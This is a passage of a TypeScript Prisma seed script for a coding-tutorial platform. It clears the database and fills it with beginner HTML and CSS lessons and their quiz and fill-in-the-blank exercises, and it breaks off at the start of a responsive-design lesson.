import { PrismaClient } from "@prisma/client";

const prisma = new PrismaClient();

/* ═══════════════════════════════════════════════════════════════════════════
   HELPER — create lesson + exercises in one call
   ═══════════════════════════════════════════════════════════════════════════ */
interface ExDef {
  type: string;
  prompt: string;
  options?: string[];
  answer: string;
  starterCode?: string;
  testCases?: any;
  language?: string;
  difficulty?: string;
  description?: string;
}

async function lesson(
  moduleId: string,
  title: string,
  order: number,
  content: string,
  exercises: ExDef[],
  type = "theory"
) {
  const l = await prisma.lesson.create({
    data: { moduleId, title, order, type, content },
  });
  if (exercises.length > 0) {
    await prisma.exercise.createMany({
      data: exercises.map((e, i) => ({
        lessonId: l.id,
        type: e.type,
        prompt: e.prompt,
        options: e.options ? JSON.stringify(e.options) : undefined,
        answer: e.answer,
        starterCode: e.starterCode,
        testCases: e.testCases ? JSON.stringify(e.testCases) : undefined,
        language: e.language,
        difficulty: e.difficulty || "easy",
        description: e.description,
        order: i + 1,
      })),
    });
  }
  return l;
}

/* ═══════════════════════════════════════════════════════════════════════════
   MAIN SEED
   ═══════════════════════════════════════════════════════════════════════════ */
async function main() {
  console.log("🌱 Seeding CodeLearn database from scratch…");

  // ── Wipe everything (order matters for FK) ──
  await prisma.flashcardReview.deleteMany();
  await prisma.flashcard.deleteMany();
  await prisma.assignmentSubmission.deleteMany();
  await prisma.assignmentExercise.deleteMany();
  await prisma.assignment.deleteMany();
  await prisma.classroomMember.deleteMany();
  await prisma.lessonAssignment.deleteMany();
  await prisma.classroom.deleteMany();
  await prisma.examAttempt.deleteMany();
  await prisma.examQuestion.deleteMany();
  await prisma.exam.deleteMany();
  await prisma.certificate.deleteMany();
  await prisma.userAchievement.deleteMany();
  await prisma.achievement.deleteMany();
  await prisma.notification.deleteMany();
  await prisma.studySession.deleteMany();
  await prisma.dailyChallenge.deleteMany();
  await prisma.bookmark.deleteMany();
  await prisma.exerciseSubmission.deleteMany();
  await prisma.exercise.deleteMany();
  await prisma.userProgress.deleteMany();
  await prisma.note.deleteMany();
  await prisma.lesson.deleteMany();
  await prisma.module.deleteMany();
  await prisma.language.deleteMany();

  console.log("  ✓ Cleared old data");

  /* ═════════════════════════════════════════════════════════════════════════
     1. LANGUAGES
     ═════════════════════════════════════════════════════════════════════════ */
  const html = await prisma.language.create({
    data: {
      name: "HTML",
      slug: "html",
      description: "The standard markup language for creating web pages. HTML describes the structure of a web page and tells the browser how to display content.",
      icon: "html5",
      color: "#E34F26",
      difficulty: "beginner",
      order: 1,
      useCases: ["Web page structure", "Email templates", "Web applications", "Documentation"],
      strengths: ["Universal browser support", "Easy to learn", "Foundation of the web", "Great documentation"],
    },
  });

  const css = await prisma.language.create({
    data: {
      name: "CSS",
      slug: "css",
      description: "Cascading Style Sheets is the language used to style and layout web pages. CSS controls colors, fonts, spacing, animations, and responsive design.",
      icon: "css3",
      color: "#1572B6",
      difficulty: "beginner",
      order: 2,
      useCases: ["Web page styling", "Responsive design", "Animations", "UI/UX design"],
      strengths: ["Separation of concerns", "Powerful layout systems", "Animation support", "Responsive design tools"],
    },
  });

  const javascript = await prisma.language.create({
    data: {
      name: "JavaScript",
      slug: "javascript",
      description: "The programming language of the web. JavaScript enables interactive web pages, server-side development, mobile apps, and much more.",
      icon: "javascript",
      color: "#F7DF1E",
      difficulty: "beginner",
      order: 3,
      useCases: ["Web development", "Server-side (Node.js)", "Mobile apps", "Desktop apps", "Game development"],
      strengths: ["Runs everywhere", "Huge ecosystem", "Full-stack capability", "Active community", "Versatile"],
    },
  });

  const python = await prisma.language.create({
    data: {
      name: "Python",
      slug: "python",
      description: "A versatile, high-level programming language known for its clean syntax and readability. Python is used in web development, data science, AI, automation, and more.",
      icon: "python",
      color: "#3776AB",
      difficulty: "beginner",
      order: 4,
      useCases: ["Data science & ML", "Web development", "Automation & scripting", "AI & deep learning", "Scientific computing"],
      strengths: ["Clean readable syntax", "Massive library ecosystem", "Great for beginners", "Versatile applications", "Strong community"],
    },
  });

  const java = await prisma.language.create({
    data: {
      name: "Java",
      slug: "java",
      description: "A robust, object-oriented programming language used for enterprise applications, Android development, and large-scale systems.",
      icon: "java",
      color: "#ED8B00",
      difficulty: "intermediate",
      order: 5,
      useCases: ["Enterprise applications", "Android development", "Web services", "Big data", "Cloud computing"],
      strengths: ["Platform independent", "Strong typing", "Enterprise-grade", "Mature ecosystem", "Excellent performance"],
    },
  });

  const csharp = await prisma.language.create({
    data: {
      name: "C#",
      slug: "csharp",
      description: "A modern, object-oriented language by Microsoft. C# is used for building Windows applications, games with Unity, web APIs, and enterprise software.",
      icon: "csharp",
      color: "#239120",
      difficulty: "intermediate",
      order: 6,
      useCases: ["Game development (Unity)", "Windows applications", "Web APIs (.NET)", "Enterprise software", "Cloud services"],
      strengths: ["Modern language features", "Strong IDE support", "Unity game engine", ".NET ecosystem", "Type safety"],
    },
  });

  const cpp = await prisma.language.create({
    data: {
      name: "C++",
      slug: "cpp",
      description: "A powerful, high-performance language used for systems programming, game engines, embedded systems, and performance-critical applications.",
      icon: "cplusplus",
      color: "#00599C",
      difficulty: "intermediate",
      order: 7,
      useCases: ["Game engines", "Systems programming", "Embedded systems", "High-performance computing", "Operating systems"],
      strengths: ["Maximum performance", "Hardware-level control", "Widely used in industry", "Rich standard library", "OOP + low-level access"],
    },
  });

  console.log("  ✓ Languages created");

  /* ═════════════════════════════════════════════════════════════════════════
     2. HTML — FROM ABSOLUTE ZERO
     ═════════════════════════════════════════════════════════════════════════ */
  // ── Module 1: What is HTML? ──
  const htmlM1 = await prisma.module.create({
    data: { languageId: html.id, title: "What is HTML?", description: "Start from zero — understand what the web is and how HTML fits in", order: 1 },
  });

  await lesson(htmlM1.id, "How the Web Works", 1, `# How the Web Works

Before we write any code, let's understand the basics of the web.

## What happens when you visit a website?

1. You type a URL like \`www.google.com\` in your browser
2. Your browser sends a request to a **server** (a computer connected to the internet)
3. The server sends back **files** — HTML, CSS, and JavaScript
4. Your browser reads those files and **renders** (displays) the page

## The Three Languages of the Web

Every website is built with three core technologies:

| Language | Purpose | Analogy |
|----------|---------|---------|
| **HTML** | Structure & content | The skeleton of a building |
| **CSS** | Style & appearance | The paint, furniture, and decoration |
| **JavaScript** | Behavior & interactivity | The electricity and plumbing |

## What is a Browser?

A **browser** (Chrome, Firefox, Safari, Edge) is a program that:
- Reads HTML files
- Applies CSS styles
- Runs JavaScript code
- Displays the final result on your screen

Think of it as a translator that converts code into visual pages.

## Key Takeaway

HTML is the **foundation** of every web page. Without HTML, there is no web page. It's the first thing your browser looks for.`, [
    { type: "quiz", prompt: "What does a web browser do?", options: ["Reads HTML and displays web pages", "Creates websites automatically", "Stores all websites", "Connects to WiFi"], answer: "Reads HTML and displays web pages" },
    { type: "quiz", prompt: "What is HTML used for?", options: ["Adding interactivity", "Structure and content", "Styling and colors", "Database management"], answer: "Structure and content" },
    { type: "quiz", prompt: "What happens when you visit a website?", options: ["Your browser sends a request to a server", "The website downloads itself", "Your computer creates the website", "Nothing happens until you click"], answer: "Your browser sends a request to a server" },
  ]);

  await lesson(htmlM1.id, "Your First HTML Page", 2, `# Your First HTML Page

Let's create your very first web page!

## The Simplest HTML Page

Every HTML page has this basic structure:

\`\`\`html
<!DOCTYPE html>
<html>
  <head>
    <title>My Page</title>
  </head>
  <body>
    <h1>Hello, World!</h1>
    <p>This is my first web page.</p>
  </body>
</html>
\`\`\`

## Breaking It Down

| Part | Meaning |
|------|---------|
| \`<!DOCTYPE html>\` | Tells the browser "this is an HTML5 document" |
| \`<html>\` | The root element — everything goes inside this |
| \`<head>\` | Information ABOUT the page (title, settings) — not visible |
| \`<title>\` | The text shown in the browser tab |
| \`<body>\` | Everything VISIBLE on the page goes here |
| \`<h1>\` | A large heading |
| \`<p>\` | A paragraph of text |

## What are Tags?

HTML uses **tags** to mark up content. Tags are words wrapped in angle brackets:

- **Opening tag**: \`<p>\`
- **Closing tag**: \`</p>\` (has a forward slash)
- **Content between**: \`<p>Hello!</p>\`

Together, the opening tag + content + closing tag = an **element**.

## Self-Closing Tags

Some tags don't need content or a closing tag:
- \`<br>\` — line break
- \`<hr>\` — horizontal line
- \`<img>\` — image

## Try It!

Create a simple page with a heading and a paragraph. Every web developer in history started with "Hello, World!" — now it's your turn.`, [
    { type: "quiz", prompt: "Which tag contains visible content on a web page?", options: ["<head>", "<title>", "<body>", "<html>"], answer: "<body>" },
    { type: "fill-blank", prompt: "Complete the tag to create a paragraph: <____>Hello</____>", answer: "p" },
    { type: "quiz", prompt: "What does <!DOCTYPE html> do?", options: ["Creates a new page", "Tells browser this is HTML5", "Adds a title", "Makes text bold"], answer: "Tells browser this is HTML5" },
    { type: "fill-blank", prompt: "The tag that sets the browser tab title is: <______>My Site</______>", answer: "title" },
  ]);

  await lesson(htmlM1.id, "Headings and Paragraphs", 3, `# Headings and Paragraphs

## Headings

HTML has 6 levels of headings, from largest (\`<h1>\`) to smallest (\`<h6>\`):

\`\`\`html
<h1>Main Title</h1>
<h2>Section Title</h2>
<h3>Subsection</h3>
<h4>Sub-subsection</h4>
<h5>Small Heading</h5>
<h6>Smallest Heading</h6>
\`\`\`

**Rules:**
- Use only ONE \`<h1>\` per page (the main title)
- Don't skip levels (don't go from \`<h1>\` to \`<h4>\`)
- Headings help search engines understand your page structure

## Paragraphs

The \`<p>\` tag creates a paragraph:

\`\`\`html
<p>This is a paragraph. It can be as long as you need.</p>
<p>This is another paragraph. There's automatically space between them.</p>
\`\`\`

## Text Formatting

\`\`\`html
<strong>Bold text</strong>
<em>Italic text</em>
<u>Underlined text</u>
<mark>Highlighted text</mark>
<small>Smaller text</small>
<del>Strikethrough text</del>
\`\`\`

## Line Breaks

HTML ignores extra spaces and line breaks in your code. To break a line:

\`\`\`html
<p>Line one<br>Line two<br>Line three</p>
\`\`\`

## Horizontal Rules

\`<hr>\` draws a horizontal line to separate sections:

\`\`\`html
<p>Section one content</p>
<hr>
<p>Section two content</p>
\`\`\``, [
    { type: "quiz", prompt: "Which heading is the largest?", options: ["<h6>", "<h1>", "<h3>", "<heading>"], answer: "<h1>" },
    { type: "quiz", prompt: "How do you make text bold in HTML?", options: ["<b> or <strong>", "<bold>", "<thick>", "<em>"], answer: "<b> or <strong>" },
    { type: "fill-blank", prompt: "To create a line break, use the <____> tag", answer: "br" },
    { type: "quiz", prompt: "How many <h1> tags should a page have?", options: ["As many as needed", "Only one", "At least three", "Exactly six"], answer: "Only one" },
  ]);

  // ── Module 2: Building Blocks ──
  const htmlM2 = await prisma.module.create({
    data: { languageId: html.id, title: "Building Blocks", description: "Links, images, lists, and tables", order: 2 },
  });

  await lesson(htmlM2.id, "Links and Navigation", 1, `# Links and Navigation

Links are what make the web a **web** — they connect pages together.

## Creating Links

The \`<a>\` (anchor) tag creates a link:

\`\`\`html
<a href="https://www.google.com">Go to Google</a>
\`\`\`

- \`href\` = the URL the link points to
- The text between the tags = what the user sees and clicks

## Types of Links

\`\`\`html
<!-- Link to another website -->
<a href="https://www.example.com">External Site</a>

<!-- Link to another page on YOUR site -->
<a href="about.html">About Us</a>

<!-- Link to a section on the same page -->
<a href="#contact">Jump to Contact</a>

<!-- Email link -->
<a href="mailto:hello@example.com">Send Email</a>
\`\`\`

## Opening Links in a New Tab

\`\`\`html
<a href="https://example.com" target="_blank">Opens in new tab</a>
\`\`\`

## Making Images Clickable

\`\`\`html
<a href="https://example.com">
  <img src="logo.png" alt="Click me">
</a>
\`\`\``, [
    { type: "quiz", prompt: "Which attribute specifies where a link goes?", options: ["src", "href", "link", "url"], answer: "href" },
    { type: "fill-blank", prompt: 'Complete: <a ____="https://google.com">Google</a>', answer: "href" },
    { type: "quiz", prompt: "How do you open a link in a new tab?", options: ['target="_blank"', 'new="tab"', 'open="new"', 'tab="true"'], answer: 'target="_blank"' },
  ]);

  await lesson(htmlM2.id, "Images and Media", 2, `# Images and Media

## Adding Images

The \`<img>\` tag displays an image:

\`\`\`html
<img src="photo.jpg" alt="A description of the image">
\`\`\`

- \`src\` = the path to the image file
- \`alt\` = description for accessibility (screen readers) and if image fails to load

## Image Sizing

\`\`\`html
<img src="photo.jpg" alt="Photo" width="300" height="200">
\`\`\`

## Image Sources

\`\`\`html
<!-- From a URL -->
<img src="https://example.com/photo.jpg" alt="Online photo">

<!-- From a local file -->
<img src="images/photo.jpg" alt="Local photo">

<!-- From a subfolder -->
<img src="./assets/logo.png" alt="Logo">
\`\`\`

## Audio and Video

\`\`\`html
<!-- Video -->
<video src="movie.mp4" controls width="640">
  Your browser does not support video.
</video>

<!-- Audio -->
<audio src="song.mp3" controls>
  Your browser does not support audio.
</audio>
\`\`\`

The \`controls\` attribute adds play/pause buttons.`, [
    { type: "quiz", prompt: "Which attribute provides a text description of an image?", options: ["src", "alt", "title", "desc"], answer: "alt" },
    { type: "fill-blank", prompt: 'Complete: <img ____="photo.jpg" alt="My photo">', answer: "src" },
    { type: "quiz", prompt: "Is <img> a self-closing tag?", options: ["Yes", "No"], answer: "Yes" },
  ]);

  await lesson(htmlM2.id, "Lists", 3, `# Lists

HTML provides two types of lists.

## Unordered Lists (Bullets)

\`\`\`html
<ul>
  <li>Apples</li>
  <li>Bananas</li>
  <li>Oranges</li>
</ul>
\`\`\`

Displays as:
- Apples
- Bananas
- Oranges

## Ordered Lists (Numbers)

\`\`\`html
<ol>
  <li>Preheat oven</li>
  <li>Mix ingredients</li>
  <li>Bake for 30 minutes</li>
</ol>
\`\`\`

Displays as:
1. Preheat oven
2. Mix ingredients
3. Bake for 30 minutes

## Nested Lists

\`\`\`html
<ul>
  <li>Fruits
    <ul>
      <li>Apple</li>
      <li>Banana</li>
    </ul>
  </li>
  <li>Vegetables
    <ul>
      <li>Carrot</li>
      <li>Broccoli</li>
    </ul>
  </li>
</ul>
\`\`\`

## Definition Lists

\`\`\`html
<dl>
  <dt>HTML</dt>
  <dd>HyperText Markup Language</dd>
  <dt>CSS</dt>
  <dd>Cascading Style Sheets</dd>
</dl>
\`\`\``, [
    { type: "quiz", prompt: "Which tag creates a bullet-point list?", options: ["<ol>", "<ul>", "<li>", "<list>"], answer: "<ul>" },
    { type: "quiz", prompt: "Which tag wraps each item in a list?", options: ["<item>", "<li>", "<il>", "<list-item>"], answer: "<li>" },
    { type: "fill-blank", prompt: "An ordered (numbered) list uses the <____> tag", answer: "ol" },
  ]);

  await lesson(htmlM2.id, "Tables", 4, `# Tables

Tables display data in rows and columns.

## Basic Table

\`\`\`html
<table>
  <tr>
    <th>Name</th>
    <th>Age</th>
    <th>City</th>
  </tr>
  <tr>
    <td>Alice</td>
    <td>25</td>
    <td>New York</td>
  </tr>
  <tr>
    <td>Bob</td>
    <td>30</td>
    <td>London</td>
  </tr>
</table>
\`\`\`

| Tag | Purpose |
|-----|---------|
| \`<table>\` | The table container |
| \`<tr>\` | Table row |
| \`<th>\` | Table header cell (bold, centered) |
| \`<td>\` | Table data cell |

## Table Sections

\`\`\`html
<table>
  <thead>
    <tr><th>Product</th><th>Price</th></tr>
  </thead>
  <tbody>
    <tr><td>Apple</td><td>$1.00</td></tr>
    <tr><td>Banana</td><td>$0.50</td></tr>
  </tbody>
  <tfoot>
    <tr><td>Total</td><td>$1.50</td></tr>
  </tfoot>
</table>
\`\`\`

## Spanning Columns and Rows

\`\`\`html
<td colspan="2">Spans two columns</td>
<td rowspan="3">Spans three rows</td>
\`\`\``, [
    { type: "quiz", prompt: "Which tag creates a table row?", options: ["<td>", "<tr>", "<th>", "<row>"], answer: "<tr>" },
    { type: "fill-blank", prompt: "Table header cells use the <____> tag", answer: "th" },
    { type: "quiz", prompt: "Which tag contains a regular data cell?", options: ["<td>", "<th>", "<tc>", "<data>"], answer: "<td>" },
  ]);

  // ── Module 3: Forms & Semantic HTML ──
  const htmlM3 = await prisma.module.create({
    data: { languageId: html.id, title: "Forms & Semantic HTML", description: "User input, semantic elements, and accessibility", order: 3 },
  });

  await lesson(htmlM3.id, "HTML Forms", 1, `# HTML Forms

Forms let users input and submit data.

## Basic Form

\`\`\`html
<form action="/submit" method="POST">
  <label for="name">Name:</label>
  <input type="text" id="name" name="name" placeholder="Enter your name">

  <label for="email">Email:</label>
  <input type="email" id="email" name="email" placeholder="you@example.com">

  <button type="submit">Submit</button>
</form>
\`\`\`

## Input Types

\`\`\`html
<input type="text">        <!-- Plain text -->
<input type="email">       <!-- Email validation -->
<input type="password">    <!-- Hidden characters -->
<input type="number">      <!-- Numbers only -->
<input type="date">        <!-- Date picker -->
<input type="checkbox">    <!-- Checkbox -->
<input type="radio">       <!-- Radio button -->
<input type="file">        <!-- File upload -->
<input type="range">       <!-- Slider -->
<input type="color">       <!-- Color picker -->
\`\`\`

## Textarea (Multi-line)

\`\`\`html
<textarea name="message" rows="4" cols="40" placeholder="Type here..."></textarea>
\`\`\`

## Select Dropdown

\`\`\`html
<select name="country">
  <option value="">Choose...</option>
  <option value="us">United States</option>
  <option value="uk">United Kingdom</option>
  <option value="ca">Canada</option>
</select>
\`\`\`

## Form Attributes

| Attribute | Purpose |
|-----------|---------|
| \`action\` | Where to send the data |
| \`method\` | How to send it (GET or POST) |
| \`required\` | Field must be filled |
| \`placeholder\` | Hint text inside the field |
| \`disabled\` | Prevents input |`, [
    { type: "quiz", prompt: "Which tag creates a text input field?", options: ["<text>", "<input>", "<field>", "<textbox>"], answer: "<input>" },
    { type: "quiz", prompt: "Which attribute makes a form field mandatory?", options: ["mandatory", "required", "must", "needed"], answer: "required" },
    { type: "fill-blank", prompt: "For a multi-line text input, use the <________> tag", answer: "textarea" },
  ]);

  await lesson(htmlM3.id, "Semantic HTML", 2, `# Semantic HTML

**Semantic** means "meaningful." Semantic HTML uses tags that describe their content, not just how it looks.

## Why Semantic HTML?

- **Accessibility**: Screen readers understand the page better
- **SEO**: Search engines rank semantic pages higher
- **Readability**: Your code is easier for other developers to read

## Non-Semantic vs Semantic

\`\`\`html
<!-- Non-semantic (BAD) -->
<div id="header">
  <div class="nav">...</div>
</div>
<div id="main">...</div>
<div id="footer">...</div>

<!-- Semantic (GOOD) -->
<header>
  <nav>...</nav>
</header>
<main>...</main>
<footer>...</footer>
\`\`\`

## Semantic Elements

| Tag | Purpose |
|-----|---------|
| \`<header>\` | Page or section header |
| \`<nav>\` | Navigation links |
| \`<main>\` | The main content (one per page) |
| \`<section>\` | A thematic section |
| \`<article>\` | Self-contained content (blog post, news article) |
| \`<aside>\` | Side content (sidebar, related links) |
| \`<footer>\` | Page or section footer |
| \`<figure>\` | Image with caption |
| \`<figcaption>\` | Caption for a figure |
| \`<time>\` | Date/time |
| \`<details>\` | Expandable content |
| \`<summary>\` | Title for details element |

## Complete Example

\`\`\`html
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>Blog</title>
</head>
<body>
  <header>
    <h1>My Blog</h1>
    <nav>
      <a href="/">Home</a>
      <a href="/about">About</a>
    </nav>
  </header>

  <main>
    <article>
      <h2>My First Post</h2>
      <time datetime="2024-01-15">January 15, 2024</time>
      <p>Welcome to my blog!</p>
    </article>
  </main>

  <aside>
    <h3>Related Links</h3>
    <ul>
      <li><a href="#">Link 1</a></li>
    </ul>
  </aside>

  <footer>
    <p>&copy; 2024 My Blog</p>
  </footer>
</body>
</html>
\`\`\``, [
    { type: "quiz", prompt: "Which tag should wrap the main navigation?", options: ["<div>", "<menu>", "<nav>", "<links>"], answer: "<nav>" },
    { type: "quiz", prompt: "Why is semantic HTML important?", options: ["It makes pages load faster", "It helps accessibility, SEO, and readability", "It adds colors", "It's required by browsers"], answer: "It helps accessibility, SEO, and readability" },
    { type: "fill-blank", prompt: "The primary content of a page goes inside the <______> element", answer: "main" },
  ]);

  console.log("  ✓ HTML lessons seeded");

  /* ═════════════════════════════════════════════════════════════════════════
     3. CSS — FROM ABSOLUTE ZERO
     ═════════════════════════════════════════════════════════════════════════ */
  const cssM1 = await prisma.module.create({
    data: { languageId: css.id, title: "Introduction to CSS", description: "What is CSS and how to add it to your pages", order: 1 },
  });

  await lesson(cssM1.id, "What is CSS?", 1, `# What is CSS?

CSS stands for **Cascading Style Sheets**. It controls how your HTML looks.

## Without CSS vs With CSS

Without CSS, every website would look like a plain document — black text on a white background with default browser styling.

CSS lets you change:
- **Colors** — text, backgrounds, borders
- **Fonts** — size, family, weight
- **Layout** — where things go on the page
- **Spacing** — margins, padding
- **Animations** — transitions, movement

## Three Ways to Add CSS

### 1. Inline (directly on an element)
\`\`\`html
<p style="color: red; font-size: 20px;">Red text</p>
\`\`\`

### 2. Internal (in the \`<head>\`)
\`\`\`html
<head>
  <style>
    p { color: blue; }
  </style>
</head>
\`\`\`

### 3. External (separate file — BEST practice)
\`\`\`html
<head>
  <link rel="stylesheet" href="styles.css">
</head>
\`\`\`
\`\`\`css
/* styles.css */
p {
  color: green;
  font-size: 18px;
}
\`\`\`

## CSS Syntax

\`\`\`css
selector {
  property: value;
  property: value;
}
\`\`\`

- **Selector**: What to style (e.g., \`p\`, \`.classname\`, \`#id\`)
- **Property**: What aspect to change (e.g., \`color\`, \`font-size\`)
- **Value**: The new value (e.g., \`red\`, \`18px\`)`, [
    { type: "quiz", prompt: "What does CSS stand for?", options: ["Computer Style Sheets", "Cascading Style Sheets", "Creative Style System", "Coded Style Sheets"], answer: "Cascading Style Sheets" },
    { type: "quiz", prompt: "Which is the recommended way to add CSS?", options: ["Inline styles", "Internal <style> tag", "External stylesheet file", "JavaScript"], answer: "External stylesheet file" },
    { type: "fill-blank", prompt: "In CSS, you write: selector { property: ______; }", answer: "value" },
  ]);

  await lesson(cssM1.id, "Selectors", 2, `# CSS Selectors

Selectors tell CSS **which elements** to style.

## Basic Selectors

\`\`\`css
/* Type selector — targets ALL elements of that type */
p { color: blue; }
h1 { font-size: 32px; }

/* Class selector — targets elements with a specific class */
.highlight { background-color: yellow; }

/* ID selector — targets ONE specific element */
#header { background-color: black; }

/* Universal selector — targets EVERYTHING */
* { margin: 0; padding: 0; }
\`\`\`

## Using Classes and IDs in HTML

\`\`\`html
<p class="highlight">This is highlighted</p>
<p class="highlight">This is also highlighted</p>
<div id="header">Only one element should have this ID</div>
\`\`\`

**Rule**: IDs must be unique; classes can be reused.

## Combining Selectors

\`\`\`css
/* Multiple classes on one element */
.bold.red { font-weight: bold; color: red; }

/* Element with class */
p.intro { font-size: 20px; }

/* Multiple selectors, same styles */
h1, h2, h3 { font-family: Arial; }

/* Descendant selector */
.card p { color: gray; }

/* Direct child */
.card > p { color: gray; }
\`\`\`

## Pseudo-classes

\`\`\`css
a:hover { color: red; }        /* When mouse hovers */
a:visited { color: purple; }   /* Already visited link */
input:focus { border: 2px solid blue; } /* When focused */
li:first-child { font-weight: bold; }   /* First item */
li:nth-child(2) { color: green; }       /* Second item */
\`\`\``, [
    { type: "quiz", prompt: "How do you select an element by its class?", options: ["#classname", ".classname", "classname", "@classname"], answer: ".classname" },
    { type: "quiz", prompt: "How do you select an element by its ID?", options: ["#id", ".id", "id", "*id"], answer: "#id" },
    { type: "fill-blank", prompt: "To style ALL elements, use the __ selector", answer: "*" },
  ]);

  await lesson(cssM1.id, "Colors and Text", 3, `# Colors and Text

## Color Values

CSS supports multiple color formats:

\`\`\`css
/* Named colors */
color: red;
color: blue;
color: tomato;

/* Hex codes (most common) */
color: #FF0000;   /* Red */
color: #00FF00;   /* Green */
color: #0000FF;   /* Blue */
color: #333;      /* Dark gray (shorthand) */

/* RGB */
color: rgb(255, 0, 0);       /* Red */
color: rgba(0, 0, 0, 0.5);   /* Semi-transparent black */

/* HSL */
color: hsl(0, 100%, 50%);    /* Red */
color: hsla(0, 100%, 50%, 0.5);
\`\`\`

## Text Properties

\`\`\`css
p {
  color: #333;                    /* Text color */
  font-size: 16px;                /* Size */
  font-family: Arial, sans-serif; /* Font */
  font-weight: bold;              /* Boldness: normal, bold, 100-900 */
  font-style: italic;             /* Italic */
  text-align: center;             /* left, center, right, justify */
  text-decoration: underline;     /* underline, line-through, none */
  text-transform: uppercase;      /* uppercase, lowercase, capitalize */
  line-height: 1.6;               /* Space between lines */
  letter-spacing: 2px;            /* Space between letters */
}
\`\`\`

## Background

\`\`\`css
div {
  background-color: #f0f0f0;
  background-image: url("bg.jpg");
  background-size: cover;
  background-position: center;
  background-repeat: no-repeat;
}
\`\`\``, [
    { type: "quiz", prompt: "What is the hex code for pure red?", options: ["#00FF00", "#FF0000", "#0000FF", "#FFFFFF"], answer: "#FF0000" },
    { type: "fill-blank", prompt: "To center text, use: text-align: ______;", answer: "center" },
    { type: "quiz", prompt: "Which property changes the font boldness?", options: ["font-bold", "font-weight", "text-bold", "font-thickness"], answer: "font-weight" },
  ]);

  // ── Module 2: Layout & Box Model ──
  const cssM2 = await prisma.module.create({
    data: { languageId: css.id, title: "Layout & Box Model", description: "Mastering spacing, layout, and responsive design", order: 2 },
  });

  await lesson(cssM2.id, "The Box Model", 1, `# The Box Model

Every HTML element is a **box**. The box model describes the space around and inside each element.

## The Four Parts

\`\`\`
┌─────────────── Margin ───────────────┐
│ ┌──────────── Border ─────────────┐  │
│ │ ┌────────── Padding ─────────┐  │  │
│ │ │                            │  │  │
│ │ │         CONTENT            │  │  │
│ │ │                            │  │  │
│ │ └────────────────────────────┘  │  │
│ └─────────────────────────────────┘  │
└──────────────────────────────────────┘
\`\`\`

1. **Content** — The actual text or image
2. **Padding** — Space between content and border
3. **Border** — A line around the padding
4. **Margin** — Space outside the border

## Setting Values

\`\`\`css
div {
  /* Individual sides */
  margin-top: 10px;
  margin-right: 20px;
  margin-bottom: 10px;
  margin-left: 20px;

  /* Shorthand: all sides */
  margin: 10px;

  /* Shorthand: vertical horizontal */
  margin: 10px 20px;

  /* Shorthand: top right bottom left */
  margin: 10px 20px 10px 20px;

  padding: 15px;
  border: 2px solid #333;
}
\`\`\`

## box-sizing: border-box

By default, padding and border ADD to the element's width. This is confusing.

\`\`\`css
/* FIX: Make width include padding and border */
* {
  box-sizing: border-box;
}
\`\`\`

This is the first thing most developers add to every project.`, [
    { type: "quiz", prompt: "What is the space BETWEEN the content and the border called?", options: ["Margin", "Spacing", "Padding", "Gap"], answer: "Padding" },
    { type: "quiz", prompt: "What is the space OUTSIDE the border called?", options: ["Padding", "Margin", "Gap", "Spacing"], answer: "Margin" },
    { type: "fill-blank", prompt: "To make width include padding: box-sizing: ______;", answer: "border-box" },
  ]);

  await lesson(cssM2.id, "Flexbox", 2, `# Flexbox

Flexbox is a layout system that makes it easy to arrange items in a row or column.

## Enabling Flexbox

\`\`\`css
.container {
  display: flex;
}
\`\`\`

That's it! The children of this container are now flex items.

## Direction

\`\`\`css
.container {
  display: flex;
  flex-direction: row;      /* Default: left to right */
  flex-direction: column;   /* Top to bottom */
  flex-direction: row-reverse;
  flex-direction: column-reverse;
}
\`\`\`

## Aligning Items

\`\`\`css
.container {
  display: flex;
  justify-content: center;      /* Horizontal alignment */
  align-items: center;          /* Vertical alignment */
  gap: 10px;                    /* Space between items */
}
\`\`\`

### justify-content values:
- \`flex-start\` — left (default)
- \`flex-end\` — right
- \`center\` — centered
- \`space-between\` — spread with space between
- \`space-around\` — spread with space around
- \`space-evenly\` — equal space everywhere

### align-items values:
- \`flex-start\` — top
- \`flex-end\` — bottom
- \`center\` — vertically centered
- \`stretch\` — fill height (default)

## Perfect Centering

\`\`\`css
/* Center anything perfectly */
.container {
  display: flex;
  justify-content: center;
  align-items: center;
  height: 100vh;
}
\`\`\`

## Flex Item Properties

\`\`\`css
.item {
  flex: 1;          /* Grow to fill space equally */
  flex-grow: 2;     /* Grow twice as much */
  flex-shrink: 0;   /* Don't shrink */
  flex-basis: 200px; /* Starting width */
}
\`\`\``, [
    { type: "quiz", prompt: "How do you enable flexbox?", options: ["position: flex", "display: flex", "layout: flex", "flex: true"], answer: "display: flex" },
    { type: "fill-blank", prompt: "To center items horizontally in a flex container: justify-content: ______;", answer: "center" },
    { type: "quiz", prompt: "Which property sets the space between flex items?", options: ["margin", "spacing", "gap", "gutter"], answer: "gap" },
  ]);

  await lesson(cssM2.id, "CSS Grid", 3, `# CSS Grid

Grid is a two-dimensional layout system — it handles both rows AND columns at the same time.

## Basic Grid

\`\`\`css
.grid {
  display: grid;
  grid-template-columns: 200px 200px 200px; /* 3 equal columns */
  gap: 16px;                                 /* Space between items */
}
\`\`\`

## Flexible Columns with fr

\`\`\`css
.grid {
  display: grid;
  grid-template-columns: 1fr 1fr 1fr;    /* 3 equal columns */
  grid-template-columns: 2fr 1fr;         /* First is twice as wide */
  grid-template-columns: repeat(3, 1fr);  /* Shorthand for 3 equal */
  gap: 16px;
}
\`\`\`

## Auto-fill for Responsive Grids

\`\`\`css
.grid {
  display: grid;
  grid-template-columns: repeat(auto-fill, minmax(250px, 1fr));
  gap: 16px;
}
\`\`\`

This creates as many columns as fit, each at least 250px wide!

## Spanning Items

\`\`\`css
.wide-item {
  grid-column: span 2;  /* Takes up 2 columns */
}
.tall-item {
  grid-row: span 2;     /* Takes up 2 rows */
}
\`\`\`

## Named Areas

\`\`\`css
.layout {
  display: grid;
  grid-template-areas:
    "header header"
    "sidebar main"
    "footer footer";
  grid-template-columns: 200px 1fr;
}
.header  { grid-area: header; }
.sidebar { grid-area: sidebar; }
.main    { grid-area: main; }
.footer  { grid-area: footer; }
\`\`\``, [
    { type: "quiz", prompt: "How do you enable CSS Grid?", options: ["display: grid", "layout: grid", "grid: true", "position: grid"], answer: "display: grid" },
    { type: "fill-blank", prompt: "The fractional unit in grid is called: ____", answer: "fr" },
    { type: "quiz", prompt: "Which property adds space between grid items?", options: ["margin", "spacing", "gap", "gutter"], answer: "gap" },
  ]);

  await lesson(cssM2.id, "Responsive Design", 4, `# Responsive Design

Responsive design makes your website look good on ALL screen sizes — phones, tablets, and desktops.

## The Viewport Meta Tag

